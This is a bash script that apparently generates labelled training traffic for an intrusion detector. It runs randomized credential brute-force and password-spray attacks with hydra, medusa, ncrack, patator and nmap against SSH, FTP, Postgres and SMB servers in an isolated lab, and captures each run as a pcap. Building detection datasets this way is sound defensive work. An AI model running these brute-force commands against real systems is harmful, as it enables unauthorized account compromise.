#!/usr/bin/env bash
# Credential brute force with randomized tool, service, pattern and pace, so the model learns
# "many failed logins" rather than one tool's fingerprint.
# Per run it picks:
#   service  ssh (any server), ftp (server-b), postgres (server-c), smb (server-b)
#   tool     hydra, medusa, ncrack, patator, nmap NSE (whichever support the service)
#   pattern  "single": 1-3 users x 50-400 passwords; "spray": 50-300 users x 2-5 passwords
#   pace     1-16 parallel tasks; 1 run in 4 is slow (1 task)
#   ending   half the runs include the real credential, so some end in success
# Wordlists are generated in the attacker container per run. Fix choices with env vars, e.g.
# SERVICE=ssh TOOL=hydra PATTERN=spray attacks/brute_force.sh run1.
# Source: random attacker (lan_a/b/c). Captured on r1's servers-facing interface.
# Isolated lab only: lab servers as targets, every run capped by `timeout`.
# Usage: attacks/brute_force.sh <prefix> [service] -> captures/<prefix>_brute_<service>.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
pick service ssh ssh ftp postgres smb; service="${2:-${SERVICE:-$service}}"
init_capture
pick_attacker
param label BRUTE_FORCE

case "$service" in
  ssh)      pick target "${servers[@]}"; port=22;   real_user=labuser;  real_pass=Pass123
            pick tool hydra medusa ncrack patator nmap ;;
  ftp)      target=10.10.10.11;          port=21;   real_user=labuser;  real_pass=Pass123
            pick tool hydra medusa ncrack patator nmap ;;
  postgres) target=10.10.10.12;          port=5432; real_user=postgres; real_pass=labpass
            pick tool hydra medusa ncrack patator nmap ;;
  smb)      target=10.10.10.11;          port=445;  real_user=labuser;  real_pass=Pass123
            pick tool hydra medusa nmap ;;
  *) echo "unknown service $service" >&2; exit 1 ;;
esac
tool="${TOOL:-$tool}"
pick pattern single single spray; pattern="${PATTERN:-$pattern}"
if [ "$pattern" = spray ]; then rint nusers 50 300; rint npass 2 5
else rint nusers 1 3; rint npass 50 400; fi
rint tasks 1 16; [ $((RANDOM % 4)) -eq 0 ] && tasks=1
pick with_real yes no
name="${prefix}_brute_${service}"

param service "$service"; param target "$target:$port"; param tool "$tool"; param pattern "$pattern"
param users "$nusers"; param passwords "$npass"; param tasks "$tasks"; param real_credential "$with_real"

# Synthetic wordlists: common account names and password shapes, plus numbered fillers.
gen="
common_u='admin root test user guest backup oracle postgres ftp www deploy support dev ops'
common_p='123456 password admin qwerty letmein welcome Summer2024! Winter2023 P@ssw0rd changeme'
{ for u in \$common_u; do echo \$u; done; i=1; while [ \$i -le $nusers ]; do echo user\$i; i=\$((i+1)); done; } | head -n $nusers > /tmp/u.txt
{ for p in \$common_p; do echo \$p; done; i=1; while [ \$i -le $npass ]; do echo Pass\$i; i=\$((i+1)); done; } | head -n $npass > /tmp/p.txt
if [ $with_real = yes ]; then
  n=\$(( (\$(wc -l < /tmp/u.txt) + 1) / 2 )); sed -i \"\${n}a $real_user\" /tmp/u.txt
  n=\$(( (\$(wc -l < /tmp/p.txt) + 1) / 2 )); sed -i \"\${n}a $real_pass\" /tmp/p.txt
fi"

case "$tool:$service" in
  hydra:postgres) cmd="hydra -L /tmp/u.txt -P /tmp/p.txt -t $tasks -I -f postgres://$target" ;;
  hydra:*)        cmd="hydra -L /tmp/u.txt -P /tmp/p.txt -t $tasks -I -f $service://$target" ;;
  medusa:smb)     cmd="medusa -U /tmp/u.txt -P /tmp/p.txt -t $tasks -f -h $target -M smbnt" ;;
  medusa:*)       cmd="medusa -U /tmp/u.txt -P /tmp/p.txt -t $tasks -f -h $target -M $service" ;;
  ncrack:postgres) cmd="ncrack -U /tmp/u.txt -P /tmp/p.txt psql://$target,CL=$tasks" ;;
  ncrack:*)       cmd="ncrack -U /tmp/u.txt -P /tmp/p.txt $service://$target,CL=$tasks" ;;
  patator:ssh)    cmd="patator ssh_login host=$target user=FILE0 password=FILE1 0=/tmp/u.txt 1=/tmp/p.txt --threads=$tasks" ;;
  patator:ftp)    cmd="patator ftp_login host=$target user=FILE0 password=FILE1 0=/tmp/u.txt 1=/tmp/p.txt --threads=$tasks" ;;
  patator:postgres) cmd="patator pgsql_login host=$target user=FILE0 password=FILE1 0=/tmp/u.txt 1=/tmp/p.txt --threads=$tasks" ;;
  nmap:postgres)  cmd="nmap -n -Pn -p$port --script pgsql-brute --script-args userdb=/tmp/u.txt,passdb=/tmp/p.txt $target" ;;
  nmap:*)         cmd="nmap -n -Pn -p$port --script $service-brute --script-args userdb=/tmp/u.txt,passdb=/tmp/p.txt $target" ;;
esac

echo "== Brute force: $cmd =="
$compose exec -T "$attacker" sh -c "$gen"
start_capture "$name"
$compose exec -T "$attacker" sh -c "timeout 240 $cmd" >/dev/null 2>&1 || true
stop_capture "$name"
echo "done: captures/$name.pcap"
